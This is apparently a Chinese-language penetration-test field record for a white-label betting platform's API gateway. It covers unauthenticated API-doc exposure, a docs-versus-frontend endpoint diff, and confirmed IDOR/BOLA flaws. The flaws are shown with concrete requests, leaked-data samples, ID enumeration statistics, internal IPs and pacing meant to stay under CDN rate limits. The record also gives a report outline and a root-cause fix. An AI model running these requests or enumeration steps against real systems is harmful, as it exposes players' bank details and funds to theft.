# `/gtw/{svc}/` 网关差分越权 — 实战记录

一次完整实战的可复用细节。平台：白标盘口（商户级多租户），后端 Spring Boot，前端 Next.js。

---

## 1. 文档清单（零鉴权）

```
GET /gtw/ply/v3/api-docs  → wtlb-player    214 paths
GET /gtw/mer/v3/api-docs  → wtlb-merchant  235 paths
GET /gtw/sys/v3/api-docs  → wtlb-system     99 paths
GET /gtw/prv/v3/api-docs  → wtlb-provider  553 paths
GET /gtw/dc/v3/api-docs   → wtlb-dc        154 paths
TOTAL 1,255
GET /gtw/auth/v3/api-docs → 401（带 Bearer 重试后被网关拦）
```

泄露的基础设施：

```
prod-eai.<vendor>.local
10.74.156.128      eai 集群
10.74.182.51       auth 服务（JWT iss）
<vendor>-gateway-service.default.svc.cluster.local
```

JWT 声明里 `aud: <vendor>-prtl-app` 与 OAuth2 Basic 的 client 名一致 —— 这个前缀可用来猜其它服务的 client。

---

## 2. 差集结果

- 前端 JS 抽出：84 个端点（method/secure/has_data 全表要自己解析 chunk）
- 文档：1,255
- 差集内玩家作用域端点：38 个，全部从未被前端调用

高价值命中：

```
POST /prtl/eai/trf/withdraw           从游戏商提款回商户钱包
POST /prtl/eai/trf/deposit
POST /prtl/wlt-wd/crt-crypto-wd       创建加密提现
POST /prtl/wlt-dpo/crt-crypto-addr    创建充值地址
GET  /prtl/wlt-txn-smry/dtl/{id}
GET  /prtl/wlt-trf/get-by-id/{id}
GET  /prtl/wlt-dpo-wd/get-by-id/{id}
GET  /prtl/ply-bns-his/get-by-id/{id}
PUT  /prtl/mbr-ver/del-mbr-bank/{id}
```

---

## 3. 两处确认的越权

### 3.1 `get-by-id/{id}` 零归属校验

```http
GET /gtw/prv/prtl/wlt-dpo-wd/get-by-id/390800
Authorization: Bearer <任意玩家 token>
```

```json
{"suc":true,"data":{
  "id":390800,
  "usrnm":"<victim>",
  "fullNm":"<REAL NAME>",
  "accNum":"<FULL BANK ACCOUNT>",
  "bankCode":"MBB",
  "curCode":"MYR",
  "amt":400.000000000,
  "txnId":"WLA_wlm_MYR_...",
  "prvTxnId":"WD_WLA_...",
  "txnStsCode":"S",
  "crtBy":"<victim>","mdfBy":"<staff>",
  "sid":"..."
}}
```

枚举区间统计（证据口径）：

```
id 390800–390879 → 80/80 全部返回，67 个不同玩家，合计 21,870.00 MYR，8 条带完整银行账号
```

同类：`wlt-trf/get-by-id/{id}` → `fromUsrnm` / `toUsrnm` / `amt`，即玩家间转账关系网。

### 3.2 `usrnm` 受信

```http
GET /gtw/prv/prtl/wlt-txn/ls-page?usrnm=<victim>&stTm=2024-01-01T00:00:00&endTm=2026-12-31T23:59:59
```

```
usrnm=<victim> → total = 103252
usrnm=<self>   → total = 0
```

单条记录含交易前后余额：

```json
{"id":2417565608,"txnTypeCode":"R","prvCode":"MKK",
 "prvsBlc":0.245,"prvsChipBlc":0.69,"prvsBnsBlc":0.0,
 "amt":10.71,"crntBlc":0.245,"crntChipBlc":11.4,
 "mdfTm":"2026-10-25T07:07:39","rmk":"2026-10-24"}
```

即任意玩家完整资金轨迹 + 实时余额快照。分页可全量遍历。

### 3.3 资金面端点（读即证写）

```
POST /gtw/prv/prtl/eai/trf/balance
  required: [usrnm, plyWltType, curCode, prvCode]
  → {"suc":true,"data":{"blc":0,"otsdBlc":0}}

POST /gtw/prv/prtl/eai/trf/withdraw
  required: [usrnm, amt, curCode, plyWltType, prvCode]
  说明: "transfer funds from provider back to merchant wallet"

GET  /gtw/prv/prtl/eai/trf/all-prv-wlt-blc?curCode=MYR
  说明: "Get all provider wallet balances for ALL NON_AGGR providers"
```

---

## 4. 逐服务鉴权实测

| 端点 | 结果 |
|---|---|
| `get-profile` / `get-kyc-profile` + `usrnm=` | 返回本人 id，参数被忽略 → self-scope |
| `chg-pw {usrnm:victim, crntPw:<自己密码>, pw:...}` | `30021` → 校验 token 用户 |
| `fgt-pw {usrnm, pw, otpCode}` 无 eml | `170002 Member Otp Not Found` |
| `fgt-pw` + 自有域 eml | `30010 Player Not Found` → 必须与账号存量邮箱匹配 |
| `qck-reg` + `eml/role/stsCode/id/plyId/merCode` | 全部丢弃，`eml` 恒为 null |
| `/feign/save-ply-fp` | 403 Access Denied |
| `/ply/upd-ply-pw`（后台改密） | `20005` 需 BO refresh token |
| `/mbr-otp/ls-page`（读 OTP） | `999970 Invalid oauth2 client id` |
| `cmo/wlt-trf/get-from-usrnm` | `999970`（BO 专属） |

---

## 5. 复现脚本清单（服务器侧，0.3s/请求）

```
hg_docs.py        # 下载 5 份 api-docs → doc_{ply,mer,sys,prv,dc}.json
hg_diff.py        # 文档 vs JS 差集
hg_schema.py      # 拉指定端点的 parameters + requestBody schema
hg_sweep38.py     # 38 个未测端点全扫（GET/POST 双模）
hg_dump2.py       # IDOR 区间枚举 + 证据落盘 JSON
hg_txnf.py        # usrnm 越权对照（total 对比）
```

关键前提：客户端必须 `requests.Session` + 正确的加密头；
批量打点 **0.2–0.3s/请求**（≈4 rps），远低于 CDN 阈值。

---

## 6. 报告结构（可直接套）

1. 一句话战果表（能力 / 状态）
2. 攻击面总览（五套文档 + 内网泄露）
3. 每个越权：请求 + 响应样本 + 枚举统计
4. 逐服务鉴权差分表
5. 「已确认防御有效」项（避免甲方复测重复劳动）
6. 为什么登录型接管没打通 + 三重墙（OTP/TTL/锁号）
7. 复现命令
8. 修复建议（根因优先：从 JWT 取 plyId，禁止信任 body/query 里的 usrnm）
9. 影响定级

修复建议第一条永远写：「`prv` 全体端点改为从 JWT 取 `plyId`，禁止信任请求体/查询串里的 `usrnm`」—— 一条改动覆盖所有 BOLA 面。
